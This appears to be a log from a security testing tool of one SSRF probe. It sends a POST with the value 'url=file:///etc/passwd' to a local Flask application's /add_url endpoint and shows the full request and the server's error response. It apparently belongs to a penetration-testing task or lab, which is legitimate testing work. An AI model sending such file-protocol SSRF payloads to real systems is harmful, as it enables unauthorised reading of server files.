# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Identifier**: ssrf_test_file_protocol
- **Call ID**: 3EOtPs3gIJqra3o50iXqMxpKfhW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=file:///etc/passwd
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/add_url
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/add_url)
[info] request packet (278 bytes):
POST /add_url HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 32
Content-Type: application/x-www-form-urlencoded

url=file%3A%2F%2F%2Fetc%2Fpasswd
[info] remote 127.0.0.1:5003 is open
[info] dns: 149ns, connect: 159.148µs, server: 32.495381ms, total: 43.968383ms
[info] response: HTTP/1.1 200 OK (body size: 61)
[info] request packet [size:278] saved to /home/djx/yakit-projects/temp/http-request-17826003.txt
[info] response packet [size:226] saved to /home/djx/yakit-projects/temp/http-response-2542422227.txt
[info] response packet (226 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 29 May 2026 13:30:22 GMT
Content-Type: application/json
Connection: close
Content-Length: 61

{
  "message": "Error in saving URL..",
  "success": false
}

``````````

## STDERR

(empty)
